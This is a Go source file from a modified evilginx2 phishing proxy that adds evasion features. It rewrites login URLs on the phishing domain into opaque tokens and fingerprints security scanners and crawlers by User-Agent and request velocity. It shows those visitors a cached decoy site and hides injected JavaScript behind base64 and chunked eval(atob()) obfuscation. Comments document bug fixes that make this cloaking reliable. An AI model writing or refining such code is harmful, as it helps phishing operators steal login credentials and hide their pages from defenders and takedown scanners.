package core

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/elazarl/goproxy"
	"github.com/kgretzky/evilginx2/log"
)

var OBFUSCATION_LEVELS = []string{"off", "low", "medium", "high", "ultra"}

// botUAIndicators — substring matches against lowercased User-Agent.
// NOTE: bare "bot" was removed deliberately: it matches real devices like
// CUBOT Android phones (UA contains "CUBOT" -> lower "cubot" -> "bot").
// Word-boundary tokens below catch Googlebot/bingbot/Slackbot while leaving
// consumer UAs alone.
var botUAIndicators = []string{
	"headlesschrome", "phantomjs", "selenium", "puppeteer",
	"curl/", "wget/", "python-requests", "go-http-client",
	"scrapy", "nikto", "sqlmap", "nmap", "masscan", "zgrab",
	"censys", "shodan",
	"bot/", "bot ", "/bot", "bot;", "bot(",
	"crawler", "spider",
}

const (
	rwTokenTTL     = 30 * 60 // seconds
	rwTokenMax     = 1000
	decoyCacheTTL  = 5 * 60 // seconds
	decoyCacheMax  = 64
	botVelocityWin = 60 // seconds
	botVelocityMax = 15 // distinct paths per window before trigger

	// [FIX 2] hard cap on the outer bg_ip_paths map (per-IP entries).
	// Even with delete-on-empty, a distributed burst hitting many IPs at
	// least once retains one outer entry per IP; this cap triggers an
	// oldest-evict sweep once the map passes it.
	bgOuterMax = 5000

	// [FIX 5] proactive prune probability — 1-in-N inserts also run the
	// full TTL sweep so rw_tokens / dc_cache don't accumulate expired
	// entries forever under the cap.
	pruneOneIn = 64
)

// Hoisted regexps - previously compiled on every request.
var (
	rewriteURLRe   = regexp.MustCompile(`https?://[^\s"'<>]+`)
	jsBlockComment = regexp.MustCompile(`/\*[\s\S]*?\*/`)
	htmlCommentRe  = regexp.MustCompile(`<!--[\s\S]*?-->`)
	htmlTagSpaceRe = regexp.MustCompile(`>\s+<`)
	// [FIX 4] script/style blocks are preserved verbatim by obfuscateHTML
	// so whitespace collapsing can't corrupt inline JS/JSON strings that
	// happen to contain ">   <".
	scriptStyleRe = regexp.MustCompile(`(?is)<(script|style)[^>]*>.*?</\1>`)
)

type rwTokenEntry struct {
	full string
	ts   int64
}

type decoyCacheEntry struct {
	body        []byte
	contentType string
	status      int
	ts          int64
}

// =====================
// Tier 2: URL rewriting
// =====================

// storeRewriteToken stores the original URL's PATH and QUERY ONLY (never the
// host) under a short hash token. The host is carried separately by req.Host
// at resolution time and swapped to the original host by replaceHostWithOriginal
// later in the request path. Callers must NOT assume the token contains the
// host — parsing the returned value as a full URL gives u.Host == "".
//
// [FIX 12] earlier the comment in http_proxy.go claimed the token stored
// host+path+query and that the resolution step pointed URL.Host at the
// original host. That was wrong: this function has always stored path+query
// only. The http_proxy.go side has been corrected to not assign URL.Host from
// the parsed token (it would have cleared URL.Host to "") and instead to set
// URL.Host together with req.Host in the replaceHostWithOriginal step.
func (p *HttpProxy) storeRewriteToken(path, query string) string {
	full := path
	if query != "" {
		full += "?" + query
	}
	h := sha256.Sum256([]byte(full))
	token := hex.EncodeToString(h[:8])

	now := time.Now().Unix()
	p.rw_mtx.Lock()
	if p.rw_tokens == nil {
		p.rw_tokens = make(map[string]rwTokenEntry)
	}
	p.rw_tokens[token] = rwTokenEntry{full: full, ts: now}
	// [FIX 5] prune on overflow OR 1-in-N inserts. Previously only on
	// overflow — stale entries below rwTokenMax lingered indefinitely.
	if len(p.rw_tokens) > rwTokenMax || rand.Intn(pruneOneIn) == 0 {
		for k, e := range p.rw_tokens {
			if now-e.ts > rwTokenTTL {
				delete(p.rw_tokens, k)
			}
		}
	}
	p.rw_mtx.Unlock()
	return token
}

func (p *HttpProxy) resolveRewriteToken(token string) (string, bool) {
	p.rw_mtx.Lock()
	defer p.rw_mtx.Unlock()
	e, ok := p.rw_tokens[token]
	if !ok {
		return "", false
	}
	if time.Now().Unix()-e.ts > rwTokenTTL {
		delete(p.rw_tokens, token)
		return "", false
	}
	return e.full, true
}

func looksLikeAuthPath(path string) bool {
	lp := strings.ToLower(path)
	for _, seg := range []string{
		"/login", "/signin", "/authorize", "/oauth", "/auth",
		"/sso", "/adfs", "/common/oauth2", "/common/oauth",
	} {
		if strings.Contains(lp, seg) {
			return true
		}
	}
	return false
}

// rewriteURLs rewrites client-visible URLs in served bodies so their path is
// replaced with /r/<token>. The rid tracking parameter is preserved.
func (p *HttpProxy) rewriteURLs(pl *Phishlet, body []byte) []byte {
	if !p.cfg.GetRewriteUrls() || pl == nil {
		return body
	}
	phishDomain, ok := p.cfg.GetSiteDomain(pl.Name)
	if !ok || phishDomain == "" {
		return body
	}
	var hosts []string
	for _, ph := range pl.proxyHosts {
		hosts = append(hosts, strings.ToLower(combineHost(ph.phish_subdomain, phishDomain)))
	}

	return []byte(rewriteURLRe.ReplaceAllStringFunc(string(body), func(raw string) string {
		trimmed := strings.TrimRight(raw, `,);`)
		trailing := raw[len(trimmed):]
		u, err := url.Parse(trimmed)
		if err != nil {
			return raw
		}
		host := strings.ToLower(u.Hostname())
		matched := false
		for _, h := range hosts {
			if host == h {
				matched = true
				break
			}
		}
		if !matched || !looksLikeAuthPath(u.Path) {
			return raw
		}
		if strings.HasPrefix(u.Path, "/r/") {
			return raw
		}
		rid := u.Query().Get("rid")
		token := p.storeRewriteToken(u.Path, u.RawQuery)
		u.Path = "/r/" + token
		u.RawQuery = ""
		if rid != "" {
			u.RawQuery = "rid=" + url.QueryEscape(rid)
		}
		return u.String() + trailing
	}))
}

// =====================
// Tier 2: Botguard
// =====================

func isStaticAsset(path string) bool {
	lp := strings.ToLower(path)
	if strings.HasPrefix(lp, "/s/") {
		return true
	}
	for _, ext := range []string{
		".css", ".js", ".png", ".jpg", ".jpeg", ".gif", ".svg",
		".ico", ".woff", ".woff2", ".ttf", ".eot", ".map",
	} {
		if strings.HasSuffix(lp, ext) {
			return true
		}
	}
	return false
}

// botguardCheck returns true when the request should be treated as a bot or
// scanner. It combines UA/header heuristics with per-IP request-velocity
// analysis. Static assets and whitelisted/session IPs are exempt.
func (p *HttpProxy) botguardCheck(req *http.Request, from_ip string, pl *Phishlet) bool {
	if !p.cfg.GetBotguard() {
		return false
	}
	if isStaticAsset(req.URL.Path) {
		return false
	}
	if pl != nil && p.isWhitelistedIP(from_ip, pl.Name) {
		return false
	}

	ua := strings.ToLower(req.UserAgent())
	for _, ind := range botUAIndicators {
		if strings.Contains(ua, ind) {
			log.Debug("botguard: UA indicator '%s' matched for %s", ind, from_ip)
			return true
		}
	}

	// Missing Accept-Language is a soft signal: privacy-hardened browsers
	// (Brave with language spoofing, Firefox privacy.spoof_english, Tor) omit
	// or strip it. Only combine with velocity, not a standalone verdict.
	if req.Header.Get("Accept-Language") == "" && p.botguardIPVelocity(from_ip, req.URL.Path) {
		log.Debug("botguard: missing Accept-Language + velocity for %s", from_ip)
		return true
	}
	return p.botguardIPVelocity(from_ip, req.URL.Path)
}

func (p *HttpProxy) botguardIPVelocity(ip, path string) bool {
	p.bg_mtx.Lock()
	defer p.bg_mtx.Unlock()

	now := time.Now().Unix()
	if p.bg_ip_paths == nil {
		p.bg_ip_paths = make(map[string]map[string]int64)
	}
	paths, ok := p.bg_ip_paths[ip]
	if !ok {
		paths = make(map[string]int64)
		p.bg_ip_paths[ip] = paths
	}
	paths[path] = now

	for k, t := range paths {
		if now-t > botVelocityWin {
			delete(paths, k)
		}
	}

	// [FIX 2] if the inner map drained to empty after pruning, delete the
	// outer entry so a rotating-IP botnet can't grow p.bg_ip_paths forever.
	// (The original code pruned the inner map but never removed the outer
	// key, so one entry per unique IP accumulated indefinitely.)
	if len(paths) == 0 {
		delete(p.bg_ip_paths, ip)
		return false
	}

	// [FIX 2] hard cap on the outer map — even with delete-on-empty, a
	// distributed burst touching many IPs at least once retains one outer
	// entry per IP. When the outer map passes bgOuterMax, sweep for IPs
	// whose most recent activity is stale and evict them.
	if len(p.bg_ip_paths) > bgOuterMax {
		for k, pp := range p.bg_ip_paths {
			anyRecent := false
			for _, t := range pp {
				if now-t <= botVelocityWin {
					anyRecent = true
					break
				}
			}
			if !anyRecent {
				delete(p.bg_ip_paths, k)
			}
		}
	}

	if len(paths) > botVelocityMax {
		log.Debug("botguard: IP velocity exceeded (%d distinct paths) for %s", len(paths), ip)
		return true
	}
	return false
}

// getProxyDial returns the current upstream proxy dialer, or nil when no
// proxy is configured. Reads p.Proxy.Tr.Dial under fp_mtx so it is
// synchronized with setProxy's write in http_proxy.go.
//
// [LOCK] setProxy (http_proxy.go) must also take fp_mtx when assigning
// p.Proxy.Tr.Dial — otherwise this read and getFingerprintRT's read (which
// already holds fp_mtx) are racing the unlocked write. The two-line change in
// setProxy is:
//
//	p.fp_mtx.Lock()
//	p.Proxy.Tr.Dial = dproxy.Dial   // or nil on disable
//	p.fp_mtx.Unlock()
//
// After that, this helper and getFingerprintRT both read under fp_mtx and the
// race is closed.
func (p *HttpProxy) getProxyDial() func(network, addr string) (net.Conn, error) {
	p.fp_mtx.Lock()
	defer p.fp_mtx.Unlock()
	if p.Proxy != nil && p.Proxy.Tr != nil {
		return p.Proxy.Tr.Dial
	}
	return nil
}

// serveDecoy reverse-proxies the configured decoy site so the visitor sees a
// legitimate-looking page on the phishing domain instead of a redirect or 403.
// The upstream fetch is routed through the fingerprinted transport (when
// enabled) and the response body is cached to avoid per-request fan-out.
func (p *HttpProxy) serveDecoy(req *http.Request) (*http.Request, *http.Response) {
	// [LOCK] use the mutex-protected getters instead of direct field reads.
	// p.cfg.general.UnauthUrl was read without a lock (races SetUnauthUrl)
	// and p.cfg.GetSiteUnauthUrl already does the right thing per-site.
	decoyURL := p.cfg.GetGeneralUnauthUrl()
	if pl := p.getPhishletByPhishHost(req.Host); pl != nil {
		if u, ok := p.cfg.GetSiteUnauthUrl(pl.Name); ok && u != "" {
			decoyURL = u
		}
	}
	if decoyURL == "" {
		return req, goproxy.NewResponse(req, "text/html", http.StatusForbidden, "")
	}

	now := time.Now().Unix()
	p.dc_mtx.Lock()
	if p.dc_cache != nil {
		if e, ok := p.dc_cache[decoyURL]; ok && now-e.ts <= decoyCacheTTL {
			p.dc_mtx.Unlock()
			return req, goproxy.NewResponse(req, e.contentType, e.status, string(e.body))
		}
	}
	p.dc_mtx.Unlock()

	// [FIX 3] when fingerprint is off, the original code fell back to
	// http.DefaultTransport — a direct connection that ignores `config proxy`.
	// The decoy fetch would leave from the VPS IP instead of through the
	// proxy. Build a proxy-dialer-aware transport in that case so the whole
	// traffic path stays consistent.
	//
	// [LOCK] read the proxy dialer via getProxyDial() so the read is
	// synchronized with setProxy's write.
	var tr http.RoundTripper
	if rt, err := p.getFingerprintRT(); err == nil && rt != nil {
		tr = rt
	} else {
		base := &http.Transport{
			Dial: (&net.Dialer{Timeout: 15 * time.Second}).Dial,
		}
		if pd := p.getProxyDial(); pd != nil {
			base.Dial = pd
		}
		tr = base
	}
	client := &http.Client{Transport: tr, Timeout: 15 * time.Second}
	upstream, err := client.Get(decoyURL)
	if err != nil {
		log.Debug("decoy: fetch failed: %v", err)
		return req, goproxy.NewResponse(req, "text/html", http.StatusForbidden, "")
	}
	defer upstream.Body.Close()

	body, err := io.ReadAll(upstream.Body)
	if err != nil {
		return req, goproxy.NewResponse(req, "text/html", http.StatusForbidden, "")
	}
	ct := upstream.Header.Get("Content-Type")
	if ct == "" {
		ct = "text/html"
	}

	p.dc_mtx.Lock()
	if p.dc_cache == nil {
		p.dc_cache = make(map[string]decoyCacheEntry)
	}
	// [FIX 5] prune on overflow OR 1-in-N inserts — stale entries below the
	// cap lingered indefinitely in the original code.
	if len(p.dc_cache) > decoyCacheMax || rand.Intn(pruneOneIn) == 0 {
		for k, e := range p.dc_cache {
			if now-e.ts > decoyCacheTTL {
				delete(p.dc_cache, k)
			}
		}
	}
	p.dc_cache[decoyURL] = decoyCacheEntry{
		body:        body,
		contentType: ct,
		status:      upstream.StatusCode,
		ts:          now,
	}
	p.dc_mtx.Unlock()

	return req, goproxy.NewResponse(req, ct, upstream.StatusCode, string(body))
}

// =====================
// Tier 2: Obfuscation
// =====================

// stripJSComments removes block comments only.
//
// NOTE: line-comment stripping (//[^\n]*) and whitespace collapsing (\s+)
// were removed on purpose:
//   - "//" inside a URL string literal ("https://example.com") matches the
//     line-comment regex and gets truncated to "https:" - every URL in the
//     script is mangled.
//   - collapsing \s+ removes newlines, and JS Automatic Semicolon Insertion
//     depends on them: "var x = 1\nvar y = 2" -> "var x = 1 var y = 2" ->
//     syntax error. Every script with implicit line-terminated statements
//     dies.
//
// Block comments are the only safe strip. Even those can theoretically appear
// inside a regex literal, so "low" is still the weakest safe level - but it
// no longer breaks URLs or ASI.
func stripJSComments(s string) string {
	s = jsBlockComment.ReplaceAllString(s, "")
	return strings.TrimSpace(s)
}

// obfuscateJSChunked encodes the script as base64, splits it into chunks,
// permutes the chunks, and emits JS that reassembles the base64 in the
// ORIGINAL order and evals atob(...) of the result.
//
// [FIX 1] The previous version built arrParts[i] = chunks[perm[i]] and
// ordParts[i] = perm[i], which made the JS read _a[_o[i]] = chunks[perm[perm[i]]].
// That equals chunks[i] only when perm is an involution (perm² = id). For an
// n-chunk script the fraction of involutions is tiny:
//
//	n=3   → 4/6      works   (33% fail)
//	n=6   → 76/720   works   (89.5% fail)
//	n=10  → 9496/3.6M works  (99.74% fail)
//
// A ~60-char script base64-encoded is ~80 chars → 14 chunks → effectively
// always broken. eval(atob(_s)) then runs scrambled base64: atob fails or
// eval throws SyntaxError and the entire client-side hardening is dead.
//
// The fix: ordParts must be the INVERSE permutation so
// _a[invPerm[i]] = chunks[i] for every i and every perm.
func obfuscateJSChunked(script string, withDecoys bool) string {
	// RawStdEncoding (no "=" padding). StdEncoding pads the trailing chunk
	// with '=', and permuting chunks moves the '=' mid-string -> atob() fails
	// on most browsers. Browsers' atob accepts unpadded base64, so raw is the
	// correct choice here.
	b64 := base64.RawStdEncoding.EncodeToString([]byte(script))
	const chunkSize = 6
	var chunks []string
	for i := 0; i < len(b64); i += chunkSize {
		end := i + chunkSize
		if end > len(b64) {
			end = len(b64)
		}
		chunks = append(chunks, b64[i:end])
	}
	n := len(chunks)
	rng := rand.New(rand.NewSource(time.Now().UnixNano()))
	perm := rng.Perm(n)

	// arrParts[i] = chunks[perm[i]]  → chunk originally at index perm[i]
	//                                       is stored at position i in _a
	var arrParts []string
	for _, idx := range perm {
		arrParts = append(arrParts, "'"+chunks[idx]+"'")
	}

	// [FIX 1] ordParts must be the INVERSE permutation:
	//   invPerm[j] = i  where  perm[i] == j
	// Then _a[invPerm[i]] = chunks[perm[invPerm[i]]] = chunks[i] → _s is
	// chunks[0]+chunks[1]+...+chunks[n-1] for every perm.
	invPerm := make([]int, n)
	for i, p := range perm {
		invPerm[p] = i
	}
	var ordParts []string
	for i := 0; i < n; i++ {
		ordParts = append(ordParts, strconv.Itoa(invPerm[i]))
	}

	js := "var _a=[" + strings.Join(arrParts, ",") + "];" +
		"var _o=[" + strings.Join(ordParts, ",") + "];" +
		"var _s='';for(var i=0;i<_o.length;i++)_s+=_a[_o[i]];" +
		"eval(atob(_s));"
	if withDecoys {
		js = "function _d(){return 0};" + js + ";_d();"
	}
	return js
}

// obfuscateJS applies the configured obfuscation level to an injected script.
func obfuscateJS(script, level string) string {
	switch level {
	case "low":
		return stripJSComments(script)
	case "medium":
		b64 := base64.StdEncoding.EncodeToString([]byte(script))
		return "eval(atob('" + b64 + "'));"
	case "high":
		return obfuscateJSChunked(script, false)
	case "ultra":
		return obfuscateJSChunked(script, true)
	default:
		return script
	}
}

// obfuscateHTML strips HTML comments and collapses inter-tag whitespace.
//
// [FIX 4] <script> and <style> blocks are preserved verbatim. The
// `>\s+<` regex matches a pattern that can legitimately appear inside an
// inline JS string literal — e.g. `const h = '<div>   <span>'` — and
// collapsing it produces invalid JS. Previously the regex ran over the
// whole HTML including script interiors.
func obfuscateHTML(body []byte) []byte {
	s := string(body)
	out := strings.Builder{}
	idx := 0
	for _, m := range scriptStyleRe.FindAllStringIndex(s, -1) {
		// obfuscate the segment before this script/style block
		seg := s[idx:m[0]]
		seg = htmlCommentRe.ReplaceAllString(seg, "")
		seg = htmlTagSpaceRe.ReplaceAllString(seg, "><")
		out.WriteString(seg)
		// copy the script/style block verbatim
		out.WriteString(s[m[0]:m[1]])
		idx = m[1]
	}
	// tail segment (or the whole body when no script/style blocks exist)
	seg := s[idx:]
	seg = htmlCommentRe.ReplaceAllString(seg, "")
	seg = htmlTagSpaceRe.ReplaceAllString(seg, "><")
	out.WriteString(seg)
	return []byte(out.String())
}

// formatObfuscationLevels is a small helper for help output / error messages.
func formatObfuscationLevels() string {
	return fmt.Sprintf("%v", OBFUSCATION_LEVELS)
}
